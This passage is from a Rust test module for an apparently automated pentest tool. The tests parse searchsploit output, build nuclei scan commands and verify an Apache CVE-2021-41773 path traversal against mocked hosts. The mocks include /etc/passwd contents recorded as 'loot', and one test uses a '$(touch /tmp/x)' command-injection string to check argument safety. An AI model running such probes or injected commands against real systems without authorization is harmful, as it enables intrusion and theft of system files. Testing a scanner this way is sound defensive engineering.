        let output = "Apache 2.4.49 CVE-2021-41773 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let candidates = parse_searchsploit(output);
        assert_eq!(candidates.len(), 1);
        assert_eq!(candidates[0].cve, Some("CVE-2021-41773".to_string()));
    }

    #[tokio::test]
    async fn verified_traversal_produces_loot_line() {
        let d = drops();
        let facts = vec![
            PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache httpd 2.4.49".into() },
        ];
        let searchsploit = "Apache 2.4.49 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, &d, |(_p, _a): (String, Vec<String>)| async {
            Some("root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nnobody:x:65534:65534:\nHTTP_CODE:200".to_string())
        }).await;
        assert!(result.loot.iter().any(|l| l.contains("VERIFIED") && l.contains("nday-path-traversal")));
    }

    #[tokio::test]
    async fn rce_exploit_is_flagged_but_not_tested() {
        let d = drops();
        let facts = vec![
            PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache httpd 2.4.49".into() },
        ];
        let searchsploit = "Apache 2.4.49/50 - Remote Code Execution | exploits/linux/remote/50512.py\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, &d, |(_p, _a): (String, Vec<String>)| async {
            panic!("runner should never be called for RCE exploits");
        }).await;
        assert!(result.loot.iter().any(|l| l.contains("nday-candidate") && l.contains("NOT auto-tested")));
        assert!(result.evidence.contains("not auto-tested"));
    }

    #[test]
    fn extracts_cves_from_text() {
        let text = "Apache 2.4.49 CVE-2021-41773 path traversal, also CVE-2021-42013";
        let cves = extract_cves(text);
        assert_eq!(cves, vec!["CVE-2021-41773", "CVE-2021-42013"]);
    }

    #[test]
    fn nuclei_command_builds_correct_url() {
        let d = drops();
        let (p, a) = nuclei_command("/path/cve-2021-41773.yaml", "10.0.0.5", 8080, 15, &d).unwrap();
        assert_eq!(p, "nuclei");
        assert!(a.contains(&"http://10.0.0.5:8080".to_string()));
        assert!(a.contains(&"-silent".to_string()));
    }

    #[test]
    fn nuclei_command_uses_https_for_443() {
        let d = drops();
        let (p, a) = nuclei_command("/path/t.yaml", "10.0.0.5", 443, 10, &d).unwrap();
        assert_eq!(p, "nuclei");
        assert!(a.contains(&"https://10.0.0.5".to_string()));
        assert!(!a.iter().any(|x| x.contains(":443")));
    }

    #[test]
    fn nuclei_template_path_stays_one_element_and_host_conflicts_drop() {
        let d = drops();
        let hostile = "/tmp/ghidra dir;$(touch /tmp/x)/cve.yaml";
        let (_, a) = nuclei_command(hostile, "::1", 443, 15, &d).unwrap();
        assert!(a.contains(&hostile.to_string()));
        assert!(a.contains(&"https://[::1]".to_string()));
        let (_, b) = nuclei_command("/path/t.yaml", "a.example:8443", 8443, 15, &d).unwrap();
        assert!(b.contains(&"https://a.example:8443".to_string()));
        assert!(nuclei_command("/path/t.yaml", "a.example:8443", 9443, 15, &d).is_none());
        assert_eq!(d.count(), 1);
    }

    /// Lay down a real template tree in a temp dir and point the lookup at it,
    /// so the test asserts the code rather than the machine it runs on. Returns
    /// the root; the caller keeps it alive for the duration.
    fn staged_template(cve: &str, year: &str) -> std::path::PathBuf {
        let root = std::env::temp_dir().join(format!("ns-tmpl-{}-{}", std::process::id(), cve));
        let dir = root.join("http/cves").join(year);
        std::fs::create_dir_all(&dir).expect("temp template dir");
        std::fs::write(dir.join(format!("{}.yaml", cve.to_lowercase())), "id: stub\n").expect("temp template");
        std::env::set_var("NEUROSPLOIT_NUCLEI_TEMPLATES", &root);
        root
    }

    #[test]
    fn the_template_lookup_follows_the_running_user_not_a_literal() {
        // The bug: "/Users/joas/nuclei-templates" was a literal in shipped
        // code, so this found nothing for every other user and every Linux
        // host not running as root — and probe_nday skips verification when it
        // finds nothing. Green on one laptop; the first CI run on Linux failed
        // it. The property is that the list DERIVES from the environment.
        let roots = super::template_roots_from(None, Some("/home/someone-else"));
        assert!(
            roots.contains(&"/home/someone-else/nuclei-templates".to_string()),
            "the running user's own templates are not looked for: {roots:?}"
        );
        assert!(
            !roots.iter().any(|r| r.contains("/Users/joas")),
            "a specific developer's home is hard-coded again: {roots:?}"
        );
        // The root and sandbox locations must survive, and an override wins.
        assert!(roots.iter().any(|r| r.starts_with("/root/")), "{roots:?}");
        let with_over = super::template_roots_from(Some("/opt/tmpl/"), Some("/home/x"));
        assert_eq!(with_over[0], "/opt/tmpl", "the override must be tried first, trailing slash trimmed");
        // No home at all (a daemon with no HOME) must still yield the system paths.
        let bare = super::template_roots_from(None, None);
        assert!(!bare.is_empty() && bare.iter().all(|r| r.starts_with('/')), "{bare:?}");
    }

    #[tokio::test]
    async fn nuclei_verified_becomes_loot() {
        let _tmpl = staged_template("CVE-2021-41773", "2021");
        let d = drops();
        let facts = vec![PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache 2.4.49".into() }];
        let searchsploit = "Apache 2.4.49 CVE-2021-41773 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, &d, |(p, a): (String, Vec<String>)| async move {
            if p == "nuclei" {
                Some("[CVE-2021-41773] [http] [critical] http://10.0.0.5:80".to_string())
            } else if p == "gh" && a.first().map(|s| s.as_str()) == Some("api") {
                None
            } else {
                None
            }
        }).await;
        assert!(result.loot.iter().any(|l| l.contains("CVE-2021-41773") && l.contains("VERIFIED")));
    }

    #[tokio::test]
    async fn failed_verification_produces_no_loot() {
        let d = drops();
        let facts = vec![
            PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache httpd 2.4.49".into() },
        ];
        let searchsploit = "Apache 2.4.49 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, &d, |(_p, _a): (String, Vec<String>)| async {
            Some("404 Not Found\nHTTP_CODE:404".to_string())
        }).await;
        assert!(!result.loot.iter().any(|l| l.contains("VERIFIED")));
    }
}
